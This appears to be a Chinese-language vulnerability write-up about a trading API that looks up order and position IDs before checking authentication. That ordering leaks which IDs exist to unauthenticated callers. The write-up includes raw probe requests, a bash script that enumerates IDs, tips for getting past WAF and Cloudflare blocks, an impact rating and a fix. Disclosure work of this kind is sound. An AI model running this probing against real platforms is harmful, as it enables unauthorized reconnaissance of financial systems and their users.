# 交易接口「先查对象后鉴权」→ 未认证对象存在性 oracle

## 1. 前置条件
- 无需登录凭据、无需 Cookie（可携带任意 UUID 的 tid 头，非必需）。
- 目标是交易/资金类自研 API，存在 POST JSON `{"id": N}` 形态的写接口：
  - `POST /api/trade/order/cancel`
  - `POST /api/trade/position/close`
- 直连测试：`--http1.1 --noproxy '*'`，固定浏览器 UA。走本地代理会拿到代理页、HTTP/2 复用会搅乱状态码观察。

## 2. 判据（三条全部满足才成立）
1. 不存在的 id → `HTTP 200` + 业务错误「订单不存在 / Order does not exist」「持仓不存在 / Position does not exist」；
2. 存在的 id → `HTTP 401` + 「请先登录 / Please log in first」；
3. 用有效账号 token 重放同一存在的 id → `200` 且动作真的执行（撤销/平仓成功），证明 401 分支**没有发生写入**，401/200 的差异只取决于对象是否存在。

第 3 条是定性关键：它同时排除了「401 其实是触发了写入保护」「200 其实是写成功」两种误判。

## 3. 实测请求（脱敏后原样可复现）

```http
POST /api/trade/order/cancel HTTP/1.1
Host: TARGET
Content-Type: application/json
User-Agent: Mozilla/5.0

{"id":16338}
```
不存在 → `HTTP/1.1 200` `{"status":"fail","code":200,"data":"Order does not exist"}`

```http
POST /api/trade/order/cancel HTTP/1.1
Host: TARGET
Content-Type: application/json

{"id":16337}
```
存在 → `HTTP/1.1 401` `{"status":"fail","code":401,"data":"Please log in first"}`

```http
POST /api/trade/position/close HTTP/1.1
Host: TARGET
Content-Type: application/json

{"id":13273}
```
存在 → `401`「请先登录」

```http
POST /api/trade/position/close HTTP/1.1
Host: TARGET
Content-Type: application/json

{"id":999999}
```
不存在 → `200`「持仓不存在」

## 4. 批量探测脚本

```bash
#!/usr/bin/env bash
# 用法: ./trade_obj_oracle.sh https://TARGET order  1 1000 16337 16338
#       ./trade_obj_oracle.sh https://TARGET position 13273 999999
HOST="${1:?usage: $0 <base_url> <order|position> <id...>}"; KIND="${2:?}"; shift 2
case "$KIND" in
  order)    EP=/api/trade/order/cancel ;;
  position) EP=/api/trade/position/close ;;
  *) echo "KIND 只能是 order|position" >&2; exit 1 ;;
esac
tmp=$(mktemp)
for id in "$@"; do
  code=$(curl -sS --http1.1 --noproxy '*' -o "$tmp" -w '%{http_code}' \
    -X POST "$HOST$EP" \
    -H 'Content-Type: application/json' \
    -H 'User-Agent: Mozilla/5.0' \
    --data "{\"id\":$id}")
  printf '%-8s HTTP %-3s %s\n' "$id" "$code" "$(tr -d '\n' < "$tmp")"
  sleep 1
done
rm -f "$tmp"
```

判读：`401 → 存在`，`200 且 data 含「不存在 / does not exist」→ 不存在`，其他码先别计入。

## 5. ID 空间估计
- ID 连续性好时可用二分定位边界；缺号多时改用「跳变区间」估计：多点采样（如 100/1000/5000/8000/12000/15000/16000/16350），取最后一个存在值与第一个持续不存在的值之间即为规模上界。
- 实测样本：1/1000/5000/8000/15000/16000/16335/16336/16337 存在；100/12000/16338/16350/999999 不存在 → 订单 ID 空间约 1.6e4 量级。
- 订单与持仓是两套独立序列，需分别采样。

## 6. 影响与定级
- 泄露：全站订单/持仓总量级、ID 分配规律、活跃度（可按时间片采样看增量）。
- 不泄露：订单内容（金额、标的、用户），因为 401 截断在内容返回之前。
- 未造成非预期写入：写操作在鉴权后才执行（已用有效账号对照确认）。
- 定级 low：信息泄露 + 鉴权顺序缺陷；若后续能从其他未授权接口（详情/列表）读到 ID 对应内容，则升级为 IDOR 高危。

## 7. 常见失败原因（逐个排除）
- **全部 401**：鉴权在路由/中间件层最前面，不存在该 oracle，换其他接口找。
- **全部 200「不存在」**：id 字段名不对（可能是 order_id / positionId）、路径大小写不对，或 WAF 统一兜底返回。
- **404 / 返回 HTML**：接口已下线，或命中 Cloudflare 挑战页 —— 补 `User-Agent`、`Content-Type: application/json`，直连并固定边缘 IP（`--resolve`）。
- **间歇性差异**：走了本地代理池，源 IP 变化触发风控；用 `--noproxy '*'` 并关闭自动轮换。
- **误判「已写入」**：只看到 401 就下结论。必须补第 2 节第 3 条的有效账号对照。

## 8. 修复建议
把对象查询移到鉴权之后，且对未认证请求统一返回 401（不区分对象是否存在）；写接口对业务错误与鉴权错误使用一致的状态码/文案。
